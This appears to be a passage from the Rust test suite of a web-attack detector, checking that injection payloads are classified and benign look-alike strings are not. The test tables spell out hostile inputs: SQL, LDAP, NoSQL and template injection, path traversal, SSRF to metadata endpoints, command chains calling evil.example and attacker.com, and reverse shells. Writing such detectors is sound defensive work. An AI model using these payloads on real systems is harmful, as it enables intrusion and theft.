            ("<%= system('id') %>", "template_code"),
            ("%{(#a=@java.lang.Runtime@getRuntime().exec('id'))}", "gadget_class"),
            ("{{7*7}}", "template_probe"),
            ("${7*7}", "template_probe"),
            ("#{ 7 * '7' }", "template_probe"),
            ("<?php system($_GET['c']); ?>", "php_code"),
            ("eval(base64_decode('c3lzdGVtKCdpZCcpOw=='))", "php_code"),
            ("<!--#exec cmd=\"id\"-->", "server_side_include"),
            ("class.module.classLoader.resources.context", "class_loader"),
            ("*)(uid=*))(|(uid=*", "ldap_filter"),
            ("admin)(&(password=*))", "ldap_filter"),
            (r#"{"$ne":null}"#, "nosql_operator"),
            ("/opt/lampp/logs/access.log", "log_file"),
            (r"c:\apache\logs\error.log", "log_file"),
            ("/var/log/messages", "log_file"),
            ("/proc/net/arp", "system_path"),
            ("/etc/hostname", "system_path"),
            ("c:WINDOWS/system32/", "system_path"),
            ("C:/inetpub/wwwroot/global.asa", "system_path"),
            ("/.netrc", "home_dotfile"),
            ("../../.bash_history", "home_dotfile"),
            ("web.config", "secret_config"),
            ("../conf/tomcat-users.xml", "secret_config"),
            ("\u{2025}\u{fe68}\u{2025}\u{fe68}etc\u{fe68}passwd", "encoded_traversal"),
            ("%c0%ae%c0%ae/etc/passwd", "encoded_traversal"),
            ("..%c1%9c..%c1%9cwindows", "encoded_traversal"),
            ("0x2e0x2e\\0x2e0x2e\\boot.ini", "encoded_traversal"),
            ("1;--sp_password", "sql_log_evasion"),
            ("exec master..xp_dirtree '//x.example/a'", "sql_procedure_call"),
            ("PRINT @@version", "sql_variable_output"),
            (" or username like char(37);", "sql_quote_from_code"),
            ("' grant connect to name; grant resource to name; --", "sql_privilege"),
            ("'create user name identified by 'pass123' --", "sql_privilege"),
            ("1 OR x=x--", "sql_tautology"),
            ("' or true--", "sql_tautology"),
            ("1 and password>0x61#a", "sql_hex_comparison"),
            ("1 AND password >= 0x6162", "sql_hex_comparison"),
            ("admin)(&)", "ldap_true_filter"),
            ("(|(objectclass=*))", "ldap_true_filter"),
            ("https://metadata.packet.net/userdata", "ssrf_cloud_metadata"),
            ("local_file:///etc/passwd", "ssrf_scheme"),
            ("jar:http://evil.example/a.jar!/", "ssrf_scheme"),
            ("http:2852039166/", "ssrf_obscured_host"),
            ("<%= %x(id) %>", "template_code"),
            ("<%= IO.popen('id').readlines() %>", "template_code"),
            ("#{`id`}", "template_code"),
            ("#{process.env.HOME}", "template_code"),
            ("${process.mainModule}", "template_internals"),
            ("', $or: [ {}, { 'a':'a", "nosql_operator"),
            ("db.users.find({password: {$ne: 1}})", "nosql_operator"),
            ("(&(uid=admin)(!(&(1=0)(userPassword=q))))", "ldap_filter"),
            ("x; id", "os_command_chain"),
            ("| whoami", "os_command_chain"),
            ("127.0.0.1 && cat /etc/passwd", "os_command_chain"),
            ("1& whoami", "os_command_chain"),
            ("`sleep 10`", "os_command_chain"),
            ("$(curl http://evil.example/s)", "os_command_chain"),
            ("| ps -ef", "os_command_chain"),
            ("&& mount", "os_command_chain"),
            ("|| timeout /t 10", "os_command_chain"),
            ("& dig $(hostname).attacker.com", "os_command_chain"),
            ("|| schtasks /query", "os_command_chain"),
            ("\" onerror=alert(1)", "event_handler"),
            ("'/onload=x", "event_handler"),
            ("#set($x=7*7)$x", "template_code"),
            ("$class.inspect(\"java.lang.System\")", "template_code"),
            ("<%= process.platform %>", "template_code"),
            ("{%print(lipsum.__globals__)%}", "template_internals"),
            ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "reverse_shell"),
            ("x | nc -e /bin/sh 10.0.0.1 4444", "reverse_shell"),
            ("powershell -nop -c \"iex(new-object net.webclient).downloadstring('http://a')\"", "reverse_shell"),
            ("certutil -urlcache -split -f http://a/a.exe", "reverse_shell"),
        ] {
            assert_eq!(name(value), Some(expected), "{value}");
        }
        for ordinary in [
            "how to use cat /etc/hosts on mac",
            "/rest/internal/2/log/safe/error",
            "td.doubleclick.net/../..2FflightList_253Fonds_253DLON-ALC",
            "/etc/sni-asset/food/videos/1/19/195/1957/19574488",
            "/etc/nologin does not exist. If /etc/nologin does exist, then its",
            "/etc/csh.cshrc Read first by every shell.",
            "/api/log/auth-user-events",
            r"C:\Windows\System32\smartscreen.exe",
            "https://ib.adnxs.com/setuid?entity=52&code=@@CRITEO_USERID@@",
            "@@CRITEO_USERID@@",
            "@@router/LOCATION_CHANGE",
            "where are the apache access logs kept?",
            "logs/2026-11-30.txt",
            "/blog/how-we-cut-our-error-logs-in-half",
            "windows 11 or macos",
            "0x61 is the letter a",
            "colors and 0x1f1f1f backgrounds",
            "my .bashrc and .zshrc dotfiles explained",
            "web.config vs appsettings.json in asp.net",
            "../assets/img/logo.png",
            "a/b/../c path normalisation",
            "execute the plan; exec summary attached",
            "char(10) is a newline in excel",
            "grant access to the shared drive",
            "dogs or cats? or both",
            "price is true or false",
            "search for (uid=jdoe) in the directory",
            "email me @@ the office",
            "0x2e is the code of a full stop",
            "1..2 or 3..5",
            "http://localhost:3000 shows your logo in dev, is that a bug?",
            "https://shop.example/cart?a=1&b=2",
            "http://example.com/",
            "http://10downingstreet.example/",
            "http://1234567.example/x",
            "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAAB",
            "java.lang.RuntimeException: connection reset",
            "Hello {{ user.name }}, your code is ${code}",
            "{{ price * quantity }}",
            "5 * 7 = 35",
            "the constructor of our prototype in the class module",
            "__init__.py and __main__ are special names",
            "a:2:{i:0;s:3:\"one\";i:1;s:3:\"two\";}",
            "copy docs/.env.example and edit it",
            "/assets/environment.js",
            "/.well-known/security.txt",
            "f(x)(y) = g(a)(b)",
            "O: that is what she said",
            "<?xml version=\"1.0\"?><a/>",
            "php: the good parts",
            "file: report.pdf",
            "rO0 is how they begin",
            "gASV",
            "Tom & Jerry; whoami is a command",
            "color:red;id=5",
            "a;id=5&b=2",
            "R&D | sleep well",
            "netstat & ifconfig explained",
            "the ps command lists processes",
            "nc is netcat, used to read and write over the network",
            "price: $10 or $20",
            "$or is a MongoDB operator",
            "Process.env holds the environment",
            "(&) means and",
            "f(x)(!y)",
            "the onload= attribute runs a script",
            "<button type=\"button\" class=\"button\" onclick=\"setLocation('/cart/')\">",
            "she's online=yes",
            "my env is dev; pwd is /home",
            "we went to mount everest",
        ] {
            assert_eq!(name(ordinary), None, "{ordinary}");
        }
    }

    #[test]
    fn attacks_other_test_sets_showed_us() {
        let name = |value: &str| construct_or_command(value.as_bytes()).map(|(name, _, _)| name);
        for (value, expected) in [
            ("db.injection.insert({success:1});", "nosql_script"),
            ("0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)", "script_delay_loop"),
            ("while(new Date);", "script_delay_loop"),
            ("\nRCPT TO: test@evil.com\n", "mail_command"),
            ("\r\nQUIT\r\n", "mail_command"),
            ("\r\nV100 CAPABILITY\r\nV101 FETCH 4791", "mail_command"),
            ("a@b.example\r\nEHLO test.com", "mail_command"),
            (r"\\::1\c$\users\default\ntuser.dat", "windows_admin_share"),
            (r"\\10.0.0.5\ADMIN$", "windows_admin_share"),
            ("| set /a 3482*7301", "os_command_chain"),
            ("|getent hosts somehost.example.&", "os_command_chain"),
            (r"; regedit /E c:\ads\file.txt HKEY_CURRENT_USER", "os_command_chain"),
            ("FOR /D %a IN (dirs) DO abc", "windows_batch_loop"),
            (":(){ :|:& };:", "fork_bomb"),
            ("@{[system 'whoami']}", "perl_interpolation"),
            ("#{require.main.constructor._load(foo)}", "node_internals"),
            ("alert.call(%20, \"XSS\");", "script_indirect_call"),
            ("alert?.(document?.cookie)", "script_indirect_call"),
            ("eval(atob(\"YWxlcnQoKQ==\"))", "script_indirect_call"),
            ("%u00abscript%u00bballert(1)%u00ab/script%u00bb", "script_disguised_tag"),
            ("<a xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"http://x.example/\"/></a>", "xml_include"),
            ("url:file://foo.bar", "ssrf_scheme"),
            ("http://[fe80::1%zone1]", "ssrf_internal_address"),
            ("userPassword:2.5.13.18:=123", "ldap_password_match"),
            ("/proc/interrupts", "system_path"),
            ("/嘍Set-cookie:crlf=injection", "encoded_header"),
            ("'||UTL_HTTP.REQUEST", "sql_server_access"),
            ("pg_sleep(__TIME__)--", "sql_server_access"),
            ("(CASE WHEN 51=51 THEN 51 ELSE NULL END)", "sql_tautology"),
            (" or 2 between 1 and 3", "sql_tautology"),
            ("1’ OR ’1’=’x’#", "sql_quote_disguised"),
            ("mod(1,1);SET @a=b'0111001101", "sql_variable_assignment"),
        ] {
            assert_eq!(name(value), Some(expected), "{value}");
        }
        for ordinary in [
            "please update the db. insert the new rows first",
            "my db.find is slow",
            "do { work } while (waiting)",
            "I want to\nquit",
            "Paper sizes:\nA4 list of printers\nA5 search results",
            "Problems:\nauth login is broken\ntop 10 fixes",
            "Hi,\nhelo is how he spells hello",
            "Dear team,\nsearch for the invoice and fetch it",
            r"\\fileserver\documents\report.docx",
            "it costs 5$/month or 50$/year",
            "set /a is how batch files do sums",
            "waiting for /dev/sda",
            "the alert calls a function; please confirm. Apply by Friday",
            "confirm.\nCall me back",
            "«Script» is a French word for scénario",
            "https://[2001:db8::1]/",
            "my userpassword: 12345",
            "pg_sleep() is a function of PostgreSQL",
            "3 or 4 between 5 and 6 pm",
            "the case when a customer = a company",
            "the boys’ or girls’ team",
            "reset; set @ 5 o'clock",
            "follow @{name} or @{[tag]}",
            "java.lang.NullPointerException at com.example.Main",
        ] {
            assert_eq!(name(ordinary), None, "{ordinary}");
        }
    }

    #[test]
    fn padding_does_not_make_the_expressions_slow() {
        let started = std::time::Instant::now();
        for word in ["case when", "\nquit", "bash", "log", "${", "*)(", "pg_sleep", "or 1 between", "\nset-cookie"] {
            for pad in [" ", "\n", "\t ", "\r\n"] {
                let pad = pad.repeat((512 << 10) / pad.len());
                for value in [format!("{word}{pad}"), format!("{pad}{word}!"), format!("{word}{pad}!{word}")] {
                    construct(value.as_bytes());
                    sql_construct(value.as_bytes());
                    header_injection(value.as_bytes());
                }
            }
        }
        // well under a second; without `short_spaces` it is many minutes
        assert!(started.elapsed().as_secs() < 30, "{:?}", started.elapsed());
    }

    #[test]
    fn padding_does_not_hide_an_attack() {
        let pad = " ".repeat(5000);
        for (value, expected) in [
            (format!("x;{pad}whoami"), "os_command_chain"),
            (format!("{pad}http://169.254.169.254/latest/meta-data/"), "ssrf_cloud_metadata"),
            (format!("a@b.example\r\n{pad}RCPT TO: x@y.example"), "mail_command"),
            (format!("CASE{pad}WHEN{pad}({pad}5=5) THEN 1"), "sql_tautology"),
        ] {
            assert_eq!(construct(value.as_bytes()).map(|c| c.0), Some(expected), "{}", value.trim());
        }
        assert_eq!(sql_construct(format!("1 AND SLEEP{pad}({pad}5)").as_bytes()), Some("sql_time_delay"));
        assert!(header_injection(format!("x\r\n{pad}Set-Cookie: a=b").as_bytes()));
        assert_eq!(short_spaces(b"one two  three\n\nfour").as_ref(), b"one two  three\n\nfour");
    }

    #[test]
    fn names_that_are_attacks() {
        let name = |text: &str| name_construct(text).map(|(name, _, score)| (name, score));
        assert_eq!(name("__proto__.isAdmin"), Some(("prototype_key", 8.0)));
        assert_eq!(name("a[__proto__][x]"), Some(("prototype_key", 8.0)));
        assert_eq!(name("constructor.prototype.debug"), Some(("prototype_key", 8.0)));
        assert_eq!(name("constructor[prototype][admin]"), Some(("prototype_key", 8.0)));
        assert_eq!(name("class.module.classLoader.resources"), Some(("class_loader", 9.0)));
        assert_eq!(name("password[$ne]"), Some(("nosql_operator", 5.0)));
        assert_eq!(name("user.$regex"), Some(("nosql_operator", 5.0)));
        assert_eq!(name("$where"), Some(("nosql_code", 9.0)));
        assert_eq!(name("filter.$where"), Some(("nosql_code", 9.0)), "code is code wherever a query is taken");
        // an application that takes queries from its clients, in the place it names for them
        assert_eq!(name("filters[title][$eq]"), None);
        assert_eq!(name("filter.age.$gt"), None);
        assert_eq!(name("where.status.$in"), None);
        // and names that only look the part
        for ordinary in ["prototype", "constructor", "product.prototype", "$type", "ObjectInstance.$type", "price_$", "user.name", "items[0][id]", "classLoader", "module.loader"] {
            assert_eq!(name(ordinary), None, "{ordinary}");
        }
    }

    #[test]
    fn streams_objects_and_injected_headers() {
        assert!(serialized_stream(b"\xac\xed\x00\x05sr\x00\x11java.util.HashMap"));
        assert!(serialized_stream(b"\x00\x01\x00\x00\x00\xff\xff\xff\xff\x01\x00"));
        assert!(serialized_stream(b"\x80\x04\x95\x20\x00\x00\x00posix\x94system\x94R."));
        assert!(!serialized_stream(b"\x89PNG\r\n\x1a\n") && !serialized_stream(b"\x80\x04.") && !serialized_stream(b""));
        assert!(php_object(br#"O:8:"stdClass":0:{}"#) && php_object(br#" C:11:"ArrayObject":0:{}"#));
        assert!(!php_object(br#"a:1:{i:0;i:1;}"#) && !php_object(b"O: yes") && !php_object(b"O:123456:\"x\"") && !php_object(b"O:"));
        assert!(header_injection(b"/home\r\nSet-Cookie: admin=1") && header_injection(b"x\nLocation: //evil.example"));
        assert!(!header_injection(b"line one\nline two: and more") && !header_injection(b"Set-Cookie: a=b"));
        let found: Vec<&[u8]> = addresses_in_path(b"/proxy/http://10.0.0.1/a/ftp://x").collect();
        assert_eq!(found, [&b"http://10.0.0.1/a/ftp://x"[..], b"ftp://x"]);
        assert_eq!(addresses_in_path(b"/plain/path").count(), 0);
        let many = b"/x".iter().chain(b"zlib://".iter().cycle().take(1 << 20)).copied().collect::<Vec<u8>>();
        assert!(addresses_in_path(&many).all(|address| address.len() <= ADDRESS_LENGTH));
    }
}
